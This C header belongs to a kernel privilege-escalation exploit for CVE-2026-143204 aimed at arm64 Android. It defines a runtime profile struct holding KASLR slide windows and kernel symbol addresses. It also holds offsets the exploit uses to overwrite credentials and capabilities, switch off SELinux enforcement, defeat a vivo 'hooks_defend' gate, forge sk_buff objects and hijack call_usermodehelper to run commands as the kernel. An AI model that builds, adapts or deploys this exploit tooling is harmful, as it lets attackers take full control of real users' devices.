// SPDX-License-Identifier: GPL-2.0-only
/*
 * CVE-2026-143204 runtime kernel profile (flat JSON object).
 *
 * One profile describes one exact kernel build.  The binary loads it at
 * runtime (`--profile PATH`, env CVE143204_PROFILE, or the default
 * path), so no kernel address, struct offset or slide window is compiled
 * in.  The parser and the runtime checks live in profile.c; the
 * consumers live in uar.c and the *.inc includes.
 *
 * Every key below is a top-level JSON key.  64-bit addresses are hex
 * strings; small integers are JSON numbers (decimal or 0x-hex; strings
 * are also accepted).
 */
#ifndef CVE143204_PROFILE_H
#define CVE143204_PROFILE_H

#include <stddef.h>

#define CVE143204_PROFILE_ENV     "CVE143204_PROFILE"
#define CVE143204_PROFILE_DEFAULT "/data/local/tmp/uar_profile.json"

struct cve143204_profile {
    /* Identity. */
    unsigned int format;
    char cve[32];
    char release[128];
    char arch[32];
    char label[96];
    unsigned int verified;
    unsigned int page_size;
    /* Empty for the legacy 6.12.58 txopt/sock_ofree chain; "umh-61821"
     * selects the 6.18.21 app-context cmsg + UMH chain. */
    char chain[32];

    /* arm64 early-KASLR slide window; the slide is align-aligned and
     * lies in [slide_min, slide_max). */
    unsigned long long slide_align;
    unsigned long long slide_min;
    unsigned long long slide_max;

    /* Link-time kernel symbols (runtime VA = link + slide). */
    unsigned long long sym_anon_pipe_buf_ops;
    unsigned long long sym_sock_ofree;
    unsigned long long sym_selinux_state;
    unsigned long long sym_module_notify_list;
    unsigned long long sym_tracepoint_sys_exit;

    /* Kernel heap pointer window used by leak fingerprints. */
    unsigned long long heap_va_min;
    unsigned long long heap_va_max;

    /* struct cred. */
    unsigned int cred_uid_off;
    unsigned int cred_euid_off;
    unsigned int cred_securebits_off;
    unsigned int cred_cap_effective_off;
    unsigned int cred_cap_bset_off;

    /* struct selinux_state (the enforcing bool word). */
    unsigned int selinux_enforcing_off;

    /* struct sock / struct tcp_sock. */
    unsigned int sk_omem_alloc_off;  /* sock_ofree atomic_sub target */
    unsigned int tcp_ooo_queue_off;  /* tcp_sock.out_of_order_queue */

    /* struct tracepoint / module_notify_list. */
    unsigned int tracepoint_funcs_off;
    unsigned int module_notify_head_off;

    /* vivo hooks_defend gate word: kprobe fetch -delta($arg2) from
     * module_sect_read and phle address = kobj - delta. */
    unsigned int phle_kobj_delta;

    /* struct ipv6_txoptions (header of the kmalloc-512 reclaim object). */
    unsigned int txopt_size;

    /* struct sk_buff. */
    unsigned int skb_sk_off;
    unsigned int skb_destructor_off;
    unsigned int skb_fclone_byte_off; /* byte holding cloned/nohdr/fclone */
    unsigned int skb_truesize_off;
    unsigned int skb_users_off;       /* must equal skb_truesize_off + 4 */

    /* struct sk_buff_fclones. */
    unsigned int fclones_skb2_off;
    unsigned int fclones_ref_off;

    /* struct binder_proc (cred leak fingerprint). */
    unsigned int binder_pid_off;
    unsigned int binder_cred_off;
    unsigned int binder_self_off;     /* freeze_wait.list self pointers */
    unsigned int binder_obj_align;

    /* struct pipe_buffer (KASLR leak read position). */
    unsigned int pipe_buffer_size;
    unsigned int pipe_buffer_ops_off;

    /* ---- Optional 6.18.21 UMH chain fields (chain == "umh-61821") ---- */
    unsigned long long sym_user_page_pipe_buf_ops;
    unsigned long long sym_sock_rmem_free;
    unsigned long long sym_sock_wfree;
    unsigned long long sym_sock_def_wakeup;
    unsigned long long sym_aio_poll_wake;
    unsigned long long sym_call_usermodehelper_exec_work;

    unsigned int leak_use_vmsplice;
    unsigned int struct_page_size;
    unsigned long long vmemmap_start;
    unsigned long long vmemmap_end;
    unsigned long long page_offset;

    /* struct sock fields used by sock_rmem_free/sock_wfree/sock_def_wakeup. */
    unsigned int sk_rmem_alloc_off;
    unsigned int sk_wmem_alloc_off;
    unsigned int sk_flags_off;
    unsigned int sk_wq_off;
    unsigned int sk_write_space_off;

    /* Extra struct sk_buff fields used by the fake skb. */
    unsigned int skb_refdst_off;
    unsigned int skb_nfct_off;
    unsigned int skb_active_extensions_off;
    unsigned int skb_head_off;

    /* Fake-page layout deltas (from BTF, see docs/ADAPT-6.18.21.md). */
    unsigned int socket_wq_head_off;   /* socket_wq.wait.head */
    unsigned int wait_func_off;        /* wait_queue_entry.func */
    unsigned int wait_entry_off;       /* wait_queue_entry.entry */
    unsigned int poll_work_sched_back; /* work_scheduled = wait - N */
    unsigned int poll_work_delta;      /* work = wait + N */
    unsigned int work_func_off;        /* work_struct.func */
    unsigned int sub_complete_off;     /* subprocess_info.complete */
    unsigned int sub_path_off;         /* subprocess_info.path */
    unsigned int sub_argv_off;         /* subprocess_info.argv */
    unsigned int sub_envp_off;         /* subprocess_info.envp */
    unsigned int sub_wait_off;         /* subprocess_info.wait */
    unsigned int completion_task_list_off;
};

int cve143204_profile_load(const char *path, struct cve143204_profile *p,
                           char *err, size_t errlen);
int cve143204_profile_check_runtime(const struct cve143204_profile *p,
                                    char *err, size_t errlen);

#endif /* CVE143204_PROFILE_H */
